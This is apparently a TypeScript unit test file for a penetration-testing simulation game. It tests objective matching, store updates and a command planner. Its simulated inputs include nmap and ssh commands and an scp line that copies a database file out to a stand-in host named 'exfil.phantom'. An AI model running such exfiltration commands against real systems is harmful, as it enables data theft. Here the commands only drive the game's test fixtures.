// src/engine/__tests__/objective_resolution_and_completion.test.ts
// Unit & Integration tests for Objective Resolution, EventBus synchronization, and Phased Commands

import { describe, it, expect, beforeEach } from 'vitest';
import { resolveObjectiveId } from '../objectiveResolver';
import { useGameStore } from '../../store/gameStore';
import { eventBus } from '../eventBus';
import { CommandRouter } from '../commandRouter';
import { PhasedExecutionEngine } from '../phased/phasedExecutionEngine';
import type { OperationState, OperationObjective } from '../types';
import { DEFAULT_CAPABILITIES } from '../modifiers/capabilities';

describe('Objective Resolution & Dynamic Matching', () => {
  const tutorialObjectives: OperationObjective[] = [
    {
      id: 'obj_recon_perimeter',
      description: 'Perform port scan on public perimeter target (10.0.1.25)',
      isCompleted: false,
      isCrownJewel: false,
      category: 'recon',
      xpReward: 50,
      creditReward: 100,
    },
    {
      id: 'obj_foothold',
      description: 'Discover backup credentials and authenticate via SSH',
      isCompleted: false,
      isCrownJewel: false,
      category: 'initial_access',
      xpReward: 100,
      creditReward: 150,
    },
    {
      id: 'obj_crown',
      description: 'Capture proof flag from /root/flag.txt',
      isCompleted: false,
      isCrownJewel: true,
      category: 'exfil',
      xpReward: 250,
      creditReward: 350,
    },
  ];

  const proceduralObjectives: OperationObjective[] = [
    {
      id: 'obj_recon_perimeter',
      description: 'Map public listening services on gateway (10.0.1.50)',
      isCompleted: false,
      isCrownJewel: false,
      category: 'recon',
      xpReward: 100,
      creditReward: 150,
    },
    {
      id: 'obj_foothold_dmz',
      description: 'Establish user foothold on perimeter gateway via credentials or web flaw',
      isCompleted: false,
      isCrownJewel: false,
      category: 'initial_access',
      xpReward: 200,
      creditReward: 300,
    },
    {
      id: 'obj_pivot_internal',
      description: 'Pivot into the internal network segment',
      isCompleted: false,
      isCrownJewel: false,
      category: 'pivot',
      xpReward: 250,
      creditReward: 400,
    },
    {
      id: 'obj_crown_jewel',
      description: 'Exfiltrate the crown jewel financial vault',
      isCompleted: false,
      isCrownJewel: true,
      category: 'exfil',
      xpReward: 500,
      creditReward: 800,
    },
  ];

  const customNumberedObjectives: OperationObjective[] = [
    {
      id: 'obj_01_recon',
      description: 'Perform network discovery against edge router',
      isCompleted: false,
      isCrownJewel: false,
      category: 'recon',
      xpReward: 100,
      creditReward: 100,
    },
    {
      id: 'obj_02_foothold',
      description: 'Obtain initial execution shell on gateway',
      isCompleted: false,
      isCrownJewel: false,
      category: 'initial_access',
      xpReward: 200,
      creditReward: 200,
    },
    {
      id: 'obj_03_loot',
      description: 'Extract customer database dump',
      isCompleted: false,
      isCrownJewel: true,
      category: 'loot',
      xpReward: 500,
      creditReward: 500,
    },
  ];

  const mockStateWith = (objectives: OperationObjective[]): OperationState => ({
    id: 'op_test_obj',
    profileId: 'prof_test',
    status: 'active',
    startedAt: '2026-10-19T00:00:00Z',
    currentDirectory: '/root',
    title: 'Operation Iron Vault',
    clientName: 'Apex Financial',
    targetCompany: 'Apex Corp',
    industry: 'FINANCIAL',
    difficulty: 2,
    seed: 'PH-OBJ-TEST',
    parTimeSeconds: 600,
    elapsedSeconds: 0,
    activeHostId: 'host_workstation',
    hosts: {
      'host_workstation': {
        id: 'host_workstation',
        hostname: 'workstation.local',
        ip: '10.0.1.10',
        os: 'Linux',
        subnet: '10.0.1.0/24',
        status: 'compromised',
        compromiseLevel: 'user',
        isPivoted: false,
        services: [],
      },
      'host_gw': {
        id: 'host_gw',
        hostname: 'gateway.apex.corp',
        ip: '10.0.1.25',
        os: 'Linux',
        subnet: '10.0.1.0/24',
        status: 'discovered',
        compromiseLevel: 'none',
        isPivoted: false,
        services: [{ port: 22, name: 'ssh', protocol: 'tcp', version: 'OpenSSH 8.9', state: 'open' }],
        files: {
          '/root/flag.txt': 'PHANTOM{obj_test_flag_2026}'
        }
      }
    },
    detection: {
      network: 0,
      host: 0,
      identity: 0,
      web: 0,
      email: 0,
      overall: 0,
      tier: 'green',
      burnedAssets: [],
      socFeed: [],
    },
    facts: [],
    credentials: [],
    objectives,
  });

  it('correctly resolves foothold objective on procedural missions (obj_foothold_dmz)', () => {
    const state = mockStateWith(proceduralObjectives);
    const resolved = resolveObjectiveId(state, 'initial_access', 'obj_foothold');
    expect(resolved).toBe('obj_foothold_dmz');
  });

  it('correctly resolves foothold objective on tutorial missions (obj_foothold)', () => {
    const state = mockStateWith(tutorialObjectives);
    const resolved = resolveObjectiveId(state, 'initial_access', 'obj_foothold_dmz');
    expect(resolved).toBe('obj_foothold');
  });

  it('correctly resolves custom numbered objective formats (obj_01_recon, obj_02_foothold, obj_03_loot)', () => {
    const state = mockStateWith(customNumberedObjectives);
    expect(resolveObjectiveId(state, 'recon')).toBe('obj_01_recon');
    expect(resolveObjectiveId(state, 'initial_access')).toBe('obj_02_foothold');
    expect(resolveObjectiveId(state, 'exfil')).toBe('obj_03_loot');
  });

  it('correctly advances to next uncompleted objective when first is already done', () => {
    const objectives: OperationObjective[] = [
      {
        id: 'obj_recon_external',
        description: 'Scan external subnet',
        isCompleted: true,
        isCrownJewel: false,
        category: 'recon',
        xpReward: 50,
        creditReward: 50,
      },
      {
        id: 'obj_recon_internal',
        description: 'Scan internal subnet',
        isCompleted: false,
        isCrownJewel: false,
        category: 'recon',
        xpReward: 100,
        creditReward: 100,
      }
    ];
    const state = mockStateWith(objectives);
    const resolved = resolveObjectiveId(state, 'recon');
    expect(resolved).toBe('obj_recon_internal');
  });
});

describe('GameStore Resilient Objective Completion & EventBus Sync', () => {
  beforeEach(() => {
    const initialObjectives: OperationObjective[] = [
      {
        id: 'obj_recon_perimeter',
        description: 'Scan perimeter',
        isCompleted: false,
        isCrownJewel: false,
        category: 'recon',
        xpReward: 50,
        creditReward: 50,
      },
      {
        id: 'obj_foothold_dmz',
        description: 'Gain DMZ foothold',
        isCompleted: false,
        isCrownJewel: false,
        category: 'initial_access',
        xpReward: 100,
        creditReward: 100,
      },
      {
        id: 'obj_crown_jewel',
        description: 'Extract crown jewel',
        isCompleted: false,
        isCrownJewel: true,
        category: 'exfil',
        xpReward: 300,
        creditReward: 300,
      }
    ];

    useGameStore.setState({
      activeOperation: {
        id: 'op_store_test',
        profileId: 'prof_test',
        status: 'active',
        startedAt: '2026-10-19T00:00:00Z',
        currentDirectory: '/root',
        title: 'Store Test Op',
        clientName: 'Test Corp',
        targetCompany: 'Test Target',
        industry: 'TECH',
        difficulty: 1,
        seed: 'TEST-SEED',
        parTimeSeconds: 600,
        elapsedSeconds: 0,
        activeHostId: 'host_workstation',
        hosts: {},
        detection: {
          network: 0,
          host: 0,
          identity: 0,
          web: 0,
          email: 0,
          overall: 0,
          tier: 'green',
          burnedAssets: [],
          socFeed: []
        },
        facts: [],
        credentials: [],
        objectives: initialObjectives
      }
    });
  });

  it('completes exact matching objective ID', () => {
    useGameStore.getState().completeObjective('obj_recon_perimeter');
    const op = useGameStore.getState().activeOperation;
    expect(op?.objectives[0].isCompleted).toBe(true);
    expect(op?.objectives[1].isCompleted).toBe(false);
  });

  it('resiliently matches and completes alias ID (obj_foothold -> obj_foothold_dmz)', () => {
    useGameStore.getState().completeObjective('obj_foothold');
    const op = useGameStore.getState().activeOperation;
    expect(op?.objectives[1].isCompleted).toBe(true);
  });

  it('resiliently matches and completes crown alias (obj_crown -> obj_crown_jewel)', () => {
    useGameStore.getState().completeObjective('obj_crown');
    const op = useGameStore.getState().activeOperation;
    expect(op?.objectives[2].isCompleted).toBe(true);
  });

  it('automatically syncs and completes objective when OBJECTIVE_COMPLETED is emitted on eventBus', () => {
    eventBus.emit({ type: 'OBJECTIVE_COMPLETED', objectiveId: 'obj_recon_perimeter' });
    const op = useGameStore.getState().activeOperation;
    expect(op?.objectives[0].isCompleted).toBe(true);
  });
});

describe('Phased Command Pipeline Objective Completion & Evidence', () => {
  beforeEach(() => {
    PhasedExecutionEngine.reset();
  });

  it('creates nmap plan with completeObjectiveId, telemetry, and evidence capture', () => {
    const state: OperationState = {
      id: 'op_phased_test',
      profileId: 'prof_test',
      status: 'active',
      startedAt: '2026-10-19T00:00:00Z',
      currentDirectory: '/root',
      title: 'Phased Test',
      clientName: 'Client',
      targetCompany: 'Target',
      industry: 'TECH',
      difficulty: 1,
      seed: 'SEED',
      parTimeSeconds: 600,
      elapsedSeconds: 0,
      activeHostId: 'host_workstation',
      hosts: {
        'host_target': {
          id: 'host_target',
          hostname: 'srv.target.corp',
          ip: '10.0.1.25',
          os: 'Linux',
          subnet: '10.0.1.0/24',
          status: 'discovered',
          compromiseLevel: 'none',
          isPivoted: false,
          services: [{ port: 80, name: 'http', protocol: 'tcp', version: 'nginx/1.22', state: 'open' }]
        }
      },
      detection: { network: 0, host: 0, identity: 0, web: 0, email: 0, overall: 0, tier: 'green', burnedAssets: [], socFeed: [] },
      facts: [],
      credentials: [],
      objectives: [
        {
          id: 'obj_recon_perimeter',
          description: 'Map perimeter',
          isCompleted: false,
          isCrownJewel: false,
          category: 'recon',
          xpReward: 50,
          creditReward: 50
        }
      ]
    };

    const res = PhasedExecutionEngine.createPlan('nmap 10.0.1.25', state, DEFAULT_CAPABILITIES);
    expect(res.plan).toBeDefined();
    expect(res.plan?.finalEvents?.completeObjectiveId).toBe('obj_recon_perimeter');
    expect(res.plan?.finalEvents?.fact).toBeDefined();
    expect(res.plan?.finalEvents?.fact?.key).toBe('ports_host_target');
    expect(state.evidenceLocker?.length).toBeGreaterThan(0);
    expect(state.evidenceLocker?.[0].type).toBe('scan_result');
  });

  it('creates ssh plan with completeObjectiveId, compromise events, and session evidence', () => {
    const state: OperationState = {
      id: 'op_phased_test',
      profileId: 'prof_test',
      status: 'active',
      startedAt: '2026-10-19T00:00:00Z',
      currentDirectory: '/root',
      title: 'Phased Test',
      clientName: 'Client',
      targetCompany: 'Target',
      industry: 'TECH',
      difficulty: 1,
      seed: 'SEED',
      parTimeSeconds: 600,
      elapsedSeconds: 0,
      activeHostId: 'host_workstation',
      hosts: {
        'host_target': {
          id: 'host_target',
          hostname: 'srv.target.corp',
          ip: '10.0.1.25',
          os: 'Linux',
          subnet: '10.0.1.0/24',
          status: 'discovered',
          compromiseLevel: 'none',
          isPivoted: false,
          services: [{ port: 22, name: 'ssh', protocol: 'tcp', version: 'OpenSSH', state: 'open' }]
        }
      },
      detection: { network: 0, host: 0, identity: 0, web: 0, email: 0, overall: 0, tier: 'green', burnedAssets: [], socFeed: [] },
      facts: [],
      credentials: [],
      objectives: [
        {
          id: 'obj_foothold_dmz',
          description: 'Establish DMZ foothold',
          isCompleted: false,
          isCrownJewel: false,
          category: 'initial_access',
          xpReward: 150,
          creditReward: 150
        }
      ]
    };

    const res = PhasedExecutionEngine.createPlan('ssh operator@10.0.1.25', state, DEFAULT_CAPABILITIES);
    expect(res.plan).toBeDefined();
    expect(res.plan?.finalEvents?.completeObjectiveId).toBe('obj_foothold_dmz');
    expect(res.plan?.finalEvents?.compromiseHostId).toBe('host_target');
    expect(res.plan?.finalEvents?.fact).toBeDefined();
    expect(state.evidenceLocker?.length).toBeGreaterThan(0);
    expect(state.evidenceLocker?.[0].tags).toContain('foothold');
  });

  it('creates scp exfil plan with completeObjectiveId for crown jewel exfiltration', () => {
    const state: OperationState = {
      id: 'op_phased_test',
      profileId: 'prof_test',
      status: 'active',
      startedAt: '2026-10-19T00:00:00Z',
      currentDirectory: '/root',
      title: 'Phased Test',
      clientName: 'Client',
      targetCompany: 'Target',
      industry: 'TECH',
      difficulty: 1,
      seed: 'SEED',
      parTimeSeconds: 600,
      elapsedSeconds: 0,
      activeHostId: 'host_target',
      hosts: {
        'host_target': {
          id: 'host_target',
          hostname: 'db.target.corp',
          ip: '10.0.2.50',
          os: 'Linux',
          subnet: '10.0.2.0/24',
          status: 'compromised',
          compromiseLevel: 'root',
          isPivoted: false,
          services: []
        }
      },
      detection: { network: 0, host: 0, identity: 0, web: 0, email: 0, overall: 0, tier: 'green', burnedAssets: [], socFeed: [] },
      facts: [],
      credentials: [],
      objectives: [
        {
          id: 'obj_crown_jewel',
          description: 'Exfiltrate database flag',
          isCompleted: false,
          isCrownJewel: true,
          category: 'exfil',
          xpReward: 500,
          creditReward: 500
        }
      ]
    };

    const res = PhasedExecutionEngine.createPlan('scp /var/data/manifest.db operator@exfil.phantom:/loot/', state, DEFAULT_CAPABILITIES);
    expect(res.plan).toBeDefined();
    expect(res.plan?.finalEvents?.completeObjectiveId).toBe('obj_crown_jewel');
    expect(state.evidenceLocker?.length).toBeGreaterThan(0);
    expect(state.evidenceLocker?.[0].tags).toContain('exfil');
  });
});
